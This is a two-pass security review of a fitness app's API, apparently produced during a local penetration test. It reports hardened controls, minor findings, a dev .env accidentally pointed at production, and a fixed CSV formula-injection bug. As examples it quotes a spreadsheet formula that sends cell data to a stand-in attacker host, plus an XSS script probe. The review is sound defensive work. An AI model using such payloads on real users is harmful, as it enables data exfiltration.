# Security review — 2026-11-20

Self-contained offensive/defensive pass against the local dev stack (Postgres on `localhost:5544`, API on `localhost:3333`, fantasy edition, commit state as of this date). Combined a static read of the security-relevant code (`common/auth.ts`, `modules/auth/*`, `config/env.ts`, `common/mail-templates.ts`, `modules/moderation`, `modules/coach`, `modules/editions`, `modules/integrations`, `modules/users/photos.controller.ts`) with live HTTP attacks against the running server using two throwaway accounts, which were deleted afterward. No production system, third party, or real user data was touched.

## Summary

The API is unusually well hardened for its stage. No exploitable vulnerability was found in authentication, session handling, authorization, or injection surfaces. The findings below are mostly minor/hardening items and one real dependency-chain action item, not live holes.

| # | Finding | Severity | Status |
|---|---|---|---|
| 1 | Three known CVEs in build/dev-tooling transitive deps (`effect`, `glob`, `minimatch`) | Low–Medium | Fixed — pnpm overrides in `pnpm-workspace.yaml`; `pnpm audit --prod` clean |
| 2 | Password-reset endpoint has a small timing gap between known/unknown email | Low | Fixed — token + email now produced off the response path |
| 3 | CORS reflects any `Origin` with `CORS_ORIGINS=*` (dev only) | Informational | By design, verify prod config |
| 4 | JWT role claim can be stale for up to 15 minutes after a role change/ban | Low | Accepted — documented below (no ban/role-change action exists yet) |
| 5 | `EDITION_TRANSFER_SECRET` silently falls back to `JWT_ACCESS_SECRET` if unset | Low (config footgun) | Fixed — fallback removed; declared in `render.yaml` |
| 6 | Stored content (display names, notes) is not sanitized server-side; safety net is consumer-side escaping | Informational | Verify |

Nothing above required write access to break; all were probed read-only or with disposable accounts.

## What was tested and held up

- **Password storage** — Argon2id with OWASP-recommended parameters (19 MiB, t=2, p=1). Login uses a precomputed dummy hash so a nonexistent-email login takes the same code path/time as a wrong password — classic enumeration vector, closed correctly.
- **JWT handling** — `alg: none` forgery, signature stripping, and garbage/tampered tokens were all rejected (401). Verification is done with `jwt.verifyAsync` against a fixed secret/algorithm, not trusting the token's own `alg` header.
- **Refresh token rotation** — Confirmed theft-detection works as designed: replaying an already-rotated refresh token doesn't just fail, it revokes the *entire token family*, including the token that had legitimately replaced it. One stolen/replayed refresh token kills the whole session tree.
- **IDOR / authorization** — Tried to read another athlete's coach-client activity feed without consent (404, correctly gated on an active `CoachConsent` row), tried staff-only endpoints as a normal user (`/staff/reviews`, `/coach/attestations/review`) → 403. Role checks via `@Roles()` + the global `JwtAuthGuard` were consistent everywhere sampled.
- **Mass assignment** — Tried to set `"role":"ADMIN"` on registration; Zod schemas strip unknown keys by default, so it was silently ignored. Account came back as `USER`.
- **Injection** — SQL-injection-style payloads in the login/register `email` field were blocked by schema validation before reaching Prisma (which uses parameterized queries throughout — no `$queryRaw`/`$executeRaw` anywhere in the codebase, so there's no raw-SQL surface at all). NoSQL/prototype-pollution-style JSON bodies (`{"$ne":null}`, `__proto__` payloads) were rejected by Zod's type checks.
- **Rate limiting** — `/auth/login` is capped at 10 req/min per client; hammering it past that returned `429` consistently. Other routes sit behind a global 300/min ceiling.
- **File upload (`PUT /me/photo`)** — Base64 is regex-validated before decoding, decoded size is capped, and the JPEG is re-encoded server-side (`cleanJpeg`) rather than stored as-is, which also strips embedded EXIF/metadata and any polyglot file tricks. `GET /photos/:id` only accepts a `ParseUUIDPipe`-validated id — path traversal and SQLi-style ids were rejected with 404 before reaching the DB.
- **Email-link pages (`/links/:action`)** — These serve raw HTML to anyone and take a `token` query param, so they're a natural XSS/open-redirect target. The action is restricted to a hardcoded whitelist, the token is regex-validated (`^[A-Za-z0-9_-]{20,256}$`) before any reflection, and every value that *is* reflected goes through manual HTML-escaping. Live `<script>` and unlisted-action payloads both came back as plain 404s with nothing reflected.
- **Transactional emails** — `mail-templates.ts` escapes every interpolated value (names, URLs) and validates that action URLs are `http(s)` before rendering, so a malicious `displayName` can't inject HTML/header content into an email sent to another user (e.g. a coach-invite email).
- **Error handling** — Forced a few error paths; the global exception filter never leaks a stack trace or internal error message to the client — unexpected errors always collapse to a generic 500 with Sentry capturing the real detail server-side only.
- **Security headers** — `helmet()` is active: CSP, HSTS, `X-Content-Type-Options: nosniff`, `X-Frame-Options`, `Referrer-Policy: no-referrer`, COOP/CORP all present on every response checked.
- **Body size limits** — A 5MB JSON payload to `/auth/register` was rejected with `413` before being parsed (1MB global limit).
- **Business-logic abuse (games/activities)** — Sudoku solve submissions are verified server-side against the actual puzzle (clue consistency, uniqueness, row/col/box validity) rather than trusting a client-asserted "solved" flag. Activity logging has sane numeric bounds (reps, duration, heart rate, etc. all clamped), so there's no obvious route to mint unlimited XP by sending extreme values.
- **Account deletion** — Requires re-entering the current password even with a valid session token, so a hijacked access token alone can't be used to destroy the account.

## Findings in detail

### 1. Known CVEs in transitive dev/build dependencies (Low–Medium)
`pnpm audit --prod` surfaced three advisories, all several levels deep in build tooling rather than runtime request-handling code:
- **High** — `effect` ≤3.22.0 (ReDoS in `Schema.TemplateLiteral`), pulled in via `@prisma/client → prisma → @prisma/config`.
- **Moderate** — `glob` ≥9.0.0 ≤14.0.1 (AbortSignal cancellation bypass → post-timeout filesystem traversal), via the mobile app's Expo/Sentry build tooling.
- **Moderate** — `minimatch` ≥7.0.0 <11.0.1 (DoS via glob-part amplification), same chain.

None of these are reachable from an HTTP request to the running API — they're CLI/bundler-time packages (`prisma generate`, `expo`, Sentry's build plugins). Risk is mainly to the build machine/CI, not to production traffic. **Fix:** run `pnpm update` to pull patched versions, or `pnpm audit fix`, and re-run `pnpm audit --prod` until clean; re-check this after any dependency bump since the tree is large (778+ packages).

### 2. Password-reset timing gap (Low)
`login` uses a dummy-hash comparison so known/unknown emails take equal time. `request-password-reset` doesn't do the equivalent — it returns `204` either way (good, no status-code leak), but a known email does one extra DB read + queues a `mail.send()` call, while an unknown email returns immediately. Measured: ~3.7ms (unknown) vs ~11ms (known) locally, with no load on the box. This is a classic, low-severity user-enumeration side channel; real-world exploitability depends on network jitter swamping ~7ms, but it's cheap to close.
**Fix:** await a constant-shaped dummy operation (e.g. a fixed-cost no-op hash or a `Promise` timer) on the "unknown email" branch so both paths take comparable wall time, mirroring the `DUMMY_HASH` pattern already used in `login`.

### 3. CORS reflects any Origin in dev (Informational)
With `CORS_ORIGINS=*` (the dev default), `app.enableCors({ origin: true })` reflects whatever `Origin` header the caller sends, with no `Access-Control-Allow-Credentials`. Verified live: a request with `Origin: https://evil.example.com` got that origin echoed back in `Access-Control-Allow-Origin`. Since the API is Bearer-token-only (no cookies), a third-party site still can't ride an authenticated session — it would need a valid access token of its own — so this isn't a live cross-site attack path. It *is* exactly what `CORS_ORIGINS=*` is documented to do, and `config/env.ts` already refuses to boot in `NODE_ENV=production` with a wildcard origin. **Action:** no code change needed; just confirm the real production/staging deployment's `CORS_ORIGINS` env var is actually set to the app's real origins before go-live (the Render config should set this explicitly).

### 4. Stale role claim in access tokens (Low)
`JwtAuthGuard` trusts the `role` baked into the access token at issue time (`common/auth.ts:64`) rather than re-reading it from the database per request. If an admin demotes a user, bans them, or a user's role otherwise changes, any access token issued before that change keeps working with the old role for up to its remaining TTL (15 minutes, `JWT_ACCESS_TTL`). This is a deliberate, common trade-off (stateless auth vs. a DB hit per request) and 15 minutes is a short blast radius, but it's worth being explicit about for the one case that matters most: banning/blocking a misbehaving account. **Options, in order of effort:** (a) accept it — document that a ban/role-change takes up to 15 min to fully propagate; (b) shorten `JWT_ACCESS_TTL` further for extra safety margin; (c) add a lightweight per-request check for a `bannedAt`/role-version flag (e.g. cache-backed) for the specific case of account suspension, without going back to a full DB read on every request.

### 5. `EDITION_TRANSFER_SECRET` fallback (Low, config footgun)
`EditionsController.transferSecret()` falls back to `JWT_ACCESS_SECRET` if `EDITION_TRANSFER_SECRET` is unset (`modules/editions/editions.controller.ts:41`). The env schema already requires a dedicated 32+ char `EDITION_TRANSFER_SECRET` in production and flags its absence — so this fallback can only matter in dev — but if it ever silently applied in a real deployment, exporting data on one edition and importing on the other would actually use each deployment's *own* `JWT_ACCESS_SECRET` rather than a value shared between Fantasy and Reality, which would just break the transfer (HMAC mismatch) rather than leak anything. Low severity, but the fallback masks a misconfiguration that would otherwise fail loudly. **Fix:** remove the fallback (or make it throw) so a missing `EDITION_TRANSFER_SECRET` in any environment other than local dev fails fast and visibly instead of quietly producing undeliverable transfer bundles.

### 6. No server-side content sanitization on free-text fields (Informational)
Fields like `displayName`, activity `notes`, and report `details` are stored exactly as submitted (confirmed live: a `displayName` of `<script>alert(1)</script>` was accepted and stored verbatim). This is not a vulnerability in the API itself — Prisma params prevent SQL injection, and the two template-rendering paths that exist (transactional HTML emails, the `/links` pages) both escape on output. The residual risk is entirely in *future* unaudited surfaces: any new admin web console, CSV/report export rendered as HTML, or any other consumer of this data that renders it without escaping. React Native's text components aren't vulnerable to HTML injection the way a web `innerHTML` would be, so the mobile app itself is a non-issue; the staff/admin console mentioned as a "next step" in `STATUS.md` is the thing to build this habit into from day one. **Recommendation:** no change needed now; when the staff console (or any future web surface) is built, treat every stored free-text field as untrusted on output, same as the email templates already do — don't rely on this review to mean the data is "clean" at rest.

## Resolution — 2026-11-20

- **Finding 1:** `pnpm-workspace.yaml` now overrides `effect` to ≥3.22.1, `glob` to ≥14.0.2 and `minimatch` to ≥11.0.1. `pnpm audit --prod` reports no known vulnerabilities. Remove the overrides once Prisma/Expo/Sentry ship patched ranges themselves.
- **Finding 2:** `AuthService.requestPasswordReset` returns right after the single user lookup for both known and unknown addresses; issuing the token and sending the email happen in the background (errors are logged, never returned). This also hides the much larger gap a real Resend call would have added in production.
- **Finding 4 (accepted):** a role change or suspension takes up to `JWT_ACCESS_TTL` (15 min) to reach access tokens already issued. Today the API has no endpoint that changes a user's role or bans an account, so nothing is affected. Whoever adds one must also revoke the user's refresh tokens (`TokensService.revokeAll`) and, if it must take effect immediately, add the per-request suspension check from option (c).
- **Finding 5:** `EditionsController` no longer falls back to `JWT_ACCESS_SECRET`; a missing `EDITION_TRANSFER_SECRET` gives a 503 and an error log. The production check also rejects the `change-me` placeholder. `render.yaml` did not declare the variable at all, so production would have refused to boot; both services now declare it (`sync: false`) and it must be set to the same value on both. `.env.example` and the test setup carry it too.

## What was not covered

- **Production/Render deployment** — nothing here touched the live/staging environment; `render.yaml`'s configuration (secrets, CORS origins, `EDITION_TRANSFER_SECRET`) should get the same checks before go-live (several are already enforced at boot by `config/env.ts`'s production validation, which is a good safety net).
- **Mobile app binary / OTA update channel, push notification payloads, HealthKit/Health Connect data handling** — out of scope for this pass (API-focused); `STATUS.md` already flags these as unverified on-device.
- **Staff/admin content-management endpoints** (`/admin/*`) — confirmed they require `@Roles(Role.ADMIN)` via code read, not separately fuzzed live since no admin test account was created (would have required `SEED_ADMIN_EMAIL`/`SEED_ADMIN_PASSWORD` or a manual DB promotion).
- **Imports module** (CSV/FitNotes/Hevy/Strong import) — schema-level validation looked bounded (regex-anchored, size-capped) on a read; not exercised live with adversarial CSV payloads (zip bombs, formula injection via `=1+1` cells, pathological regex backtracking inputs).
- **Full dependency tree** — `pnpm audit --prod` only; a `pnpm audit` including devDependencies may surface more (lower-risk, build-time-only) advisories.
- **Load/DoS testing** — rate limiting was confirmed to engage, but no sustained load test was run against the throttler or the DB connection pool.

## Suggested next steps, in priority order

1. `pnpm update` (or targeted overrides) to clear the `effect`/`glob`/`minimatch` advisories, then re-run `pnpm audit --prod`.
2. Add timing-equalization to `request-password-reset`'s unknown-email branch (finding 2).
3. Make the `EDITION_TRANSFER_SECRET` fallback fail loudly instead of silently substituting `JWT_ACCESS_SECRET` (finding 5).
4. Decide and document the acceptable propagation delay for role/ban changes (finding 4); revisit if/when a moderation "ban" action is added that needs to take effect immediately.
5. Before any production deploy: confirm `CORS_ORIGINS`, `EDITION_TRANSFER_SECRET`, `JWT_ACCESS_SECRET`/`JWT_REFRESH_SECRET`, and `RESEND_API_KEY` are all real, distinct, non-placeholder values on Render — `config/env.ts` will refuse to boot otherwise, which is the right failsafe; this step is really just "trust that check."
6. When building the staff/admin web console (already on the `STATUS.md` roadmap), carry over the same output-escaping discipline used in `mail-templates.ts` and `links.controller.ts` for every free-text field it renders.

**Not verified:** this review is static reading plus live testing of the Fantasy-edition dev server only; the Reality-edition deployment, the production Render environment, and the mobile client were not exercised.

---

## Second pass — 2026-11-29

Re-ran the same style of review after ~20 commits (billing/RevenueCat subscriptions, creator payouts, R2 photo storage, a staff inbox, guild expansion, report/take-down, i18n). All three fixes from the first pass were confirmed still in place by reading the current code before re-testing anything.

### Before anything else: local `.env` was pointed at the live Render database

`apps/api/.env` had **two `DATABASE_URL` lines**. The first (commented, documented) pointed at the local Docker Postgres; a second line appended lower in the file — with the real Resend API key and `PUBLIC_API_URL=https://ascensis-api.onrender.com` right after it — silently overrode it, because dotenv keeps the *last* occurrence of a repeated key. **Local `pnpm api:dev` was therefore talking to the live Render Postgres and would have sent real mail through the production Resend key**, not the local test database the `docker-compose:` comment above it describes. This is almost certainly leftover from testing a production deploy and forgetting to revert the local file.

- Checked first, before anything else: `.env` is correctly gitignored (`.env`, `.env.*`) and has never been committed — `git log --all --full-history -- apps/api/.env` returns nothing. This did **not** leak through the repo; it was a local-machine-only exposure.
- A read-only `prisma migrate status` was the only command run against that connection before this was caught; it failed to connect ("Server has closed the connection") and changed nothing.
- **Fixed, with your go-ahead:** the stray `DATABASE_URL` override, the live `RESEND_API_KEY`, and the production `PUBLIC_API_URL` are now commented out in `apps/api/.env` (not deleted, so they're there for reference) with a note explaining why. Local dev now resolves to `localhost:5544` again, and no real emails can be sent locally until a key is deliberately put back.
- **Recommendation:** this class of mistake (a second, lower, undocumented key silently winning) is easy to reintroduce. Consider either a startup check that warns on duplicate keys in `.env`, or just a habit of `grep -c '^DATABASE_URL=' apps/api/.env` before trusting what a session is connected to.

### Findings this pass

| # | Finding | Severity | Status |
|---|---|---|---|
| 7 | Local `.env` silently pointed dev at the production database + a live email key (see above) | High (operational) | Fixed |
| 8 | **CSV/formula injection in `GET /organisations/:id/roster.csv`** | Medium | Fixed |
| 9 | Paid features are not yet enforced server-side (`enforced: false`) | Informational | By design, confirm before charging |

#### 8. CSV/formula injection in the club roster export (Medium)

`OrgsController.roster()` (`modules/orgs/orgs.controller.ts:235`) builds a CSV of each member's `user_id, display_name, role, joined_at` and sends it with `Content-Type: text/csv`. The `csv()` helper only doubles embedded quotes — it does nothing about a value that *starts* with `=`, `+`, `-`, `@`, or a tab, which Excel, Google Sheets, Numbers, and LibreOffice Calc all treat as the start of a formula when the file is opened. `display_name` is free text a member fully controls (`z.string().trim().min(2).max(40)`, no character restriction).

**Reproduced live, end to end, with throwaway accounts:**
1. Created a test creator code and gave a test account ("A") the free club that comes with it (the normal creator-club flow).
2. Set a second test account's ("B") display name to `=1+1` via `PATCH /me/profile` — accepted with no complaint.
3. B joined A's club with the creator code (`POST /organisations/join`) — a completely ordinary, self-service action any member can take.
4. A, as the club's organiser, exported the roster (`GET /organisations/:id/roster.csv`). The raw response:
   ```
   user_id,display_name,role,joined_at
   "4ecd7628-...","Audit2A","organiser","2026-11-29T01:27:41.879Z"
   "63b9df11-...","=1+1","member","2026-11-29T01:27:41.981Z"
   ```
   That cell is a live formula the moment the file is opened in a spreadsheet, not an escaped string.

A real attacker's payload wouldn't be `=1+1` — it would be something like `=HYPERLINK("https://attacker.example/c?v="&A1,"Open")` (exfiltrates other cells in the sheet to an attacker URL when clicked, or auto-opens in older Excel/Sheets configurations) or, on an unpatched/legacy Excel install with DDE still enabled, a command-execution payload. The victim is whoever runs a club and exports its roster — i.e. exactly the kind of non-technical "creator"/organiser this feature is for. This needs **no special access**: any member who can join a club (self-service, no approval) can poison the export every organiser of that club will eventually run.

**Fix:** before quoting, prefix any value whose first character is `=`, `+`, `-`, `@`, tab, or CR with a single quote `'` (the standard mitigation — spreadsheet apps then show it as literal text, not a formula). Apply it in the shared `csv()` helper in `orgs.controller.ts` so every column is covered, and audit for any other CSV/XLSX export before it ships (none other than this one exists today — `imports.controller.ts`'s `csv` field is an *input*, parsed as data, never re-exported or opened server-side, so it's not subject to this).
```js
const UNSAFE_LEADING = /^[=+\-@\t\r]/;
const csv = (value: unknown) => {
  const s = String(value ?? '');
  return `"${(UNSAFE_LEADING.test(s) ? `'${s}` : s).replaceAll('"', '""')}"`;
};
```

**Fixed.** Applied exactly the snippet above to `orgs.controller.ts`'s `csv()` helper, then re-ran the same reproduction with fresh throwaway accounts against the running local server: `B`'s `=1+1` display name now comes back in the export as `"'=1+1"` — the leading apostrophe makes every spreadsheet app treat it as literal text rather than a formula. Test accounts and the throwaway creator/club rows were deleted afterward (`DELETE /me` for the accounts, direct cleanup for the `Influencer`/`Organisation` rows); zero rows remain.

#### 9. Paid features not yet enforced (Informational)
`GET /me/entitlements` returned `"enforced": false` for both `coach` and `organisations` during testing, and `requires-feature.ts`'s `@RequiresFeature()` guard presumably respects that same flag (matches the `STATUS.md`/commit history note "Plans coming soon while billing is off"). This is clearly deliberate for the current soft-launch state, not a bug — flagging only so it's on record: before the paywall is actually turned on, re-test that `@RequiresFeature('organisations')` on `POST /organisations` (and any other gated route) truly blocks a user with no entitlement once `enforced` flips to `true`.

### What else was tested and held up this pass

- **RevenueCat webhook (`POST /billing/revenuecat/webhook`)** — forged events with no `Authorization` header and with a garbage one were both rejected `401` before any entitlement sync ran. The comparison uses `timingSafeEqual` with a length check first (correct pattern — `timingSafeEqual` throws on mismatched lengths rather than returning false).
- **Billing/admin endpoints** (`/admin/subscriptions`, `/admin/entitlements/comp`, `DELETE /admin/entitlements/comp/:userId/:feature`) — all `403` for a verified non-admin account; worked correctly for an admin test account (promoted via direct DB write for testing, since no email provider is configured locally).
- **New email-verification gate** (`EMAIL_NOT_VERIFIED`, `common/auth.ts`) — fails closed by default: every route needs `@AllowUnverified()` explicitly or it 403s an unverified account, including ones I expected to slip through. This blocked most of my initial test battery until I verified the test accounts directly in the DB, which is itself a good sign.
- **Staff inbox** (`/staff/counts`, `/staff/reports`, `/staff/reports/:id/decision`, `/staff/reports/:id/remove-photo`) — `403` for a non-admin account throughout; a user can't resolve or dismiss their own filed report (also `403`, preventing a reporter from "reviewing" themselves).
- **Referral/creator codes** — one code per account enforced (`409` on a second attach attempt), creator management (`/admin/creators*`) is admin-only, the public report page (`/creators/report/:token`) only resolves a hashed token, not the influencer id, and returns the same 404 shape for a garbage token as for a real-but-wrong one (no distinguishing signal). The `/c/:code` club-share page HTML-escapes the code even when it's an XSS-shaped string (tested a `<script>` payload as the code param; came back as a clean 404, nothing reflected).
- **Guild role/permission logic** (`guilds.controller.ts`) — an officer cannot kick another officer or the leader (`target.role === 'leader' || (actor.role === 'officer' && target.role !== 'member')` guard), and transferring leadership atomically demotes the outgoing leader to officer in the same transaction rather than leaving two leaders or a gap.
- **R2 photo storage abstraction** (`common/photo-storage.ts`) — not reachable from this pass (no R2 credentials configured locally, so photos still store in Postgres as designed), but the code read cleanly: keys are namespaced by owner id/guild id/org id, signed URLs are short-lived, and `discardPrefix` is used on account/guild deletion to avoid orphaned objects. Worth a follow-up live check once R2 credentials exist in a test environment.
- **Regression checks** (JWT `alg:none` forgery, mass-assignment of `role`, SQLi-style payloads, CORS origin reflection in dev, login rate limiting) — all still behave exactly as in the first pass.

### Suggested next steps, in priority order (this pass)

1. ~~Fix the CSV injection in `roster.csv` (finding 8)~~ — done, see above. **Deploy this to the API (push/deploy as usual) — it's a server-only change, no mobile build or EAS/TestFlight needed.**
2. Double-check no other local `.env` (or `.env.*`) file on this machine has a similar trailing override before the next session that runs `pnpm api:dev` or any seed/test script.
3. Before turning on billing enforcement, explicitly re-test that `@RequiresFeature()` blocks the gated actions (finding 9).
4. Carry the same CSV-injection check forward to any future export (the organiser belt/roster screens, a staff export, anything that writes a spreadsheet file from user-controlled text).

**Not verified this pass:** R2-backed photo storage (no credentials locally), the Reality edition, the production Render deployment, and the mobile client.
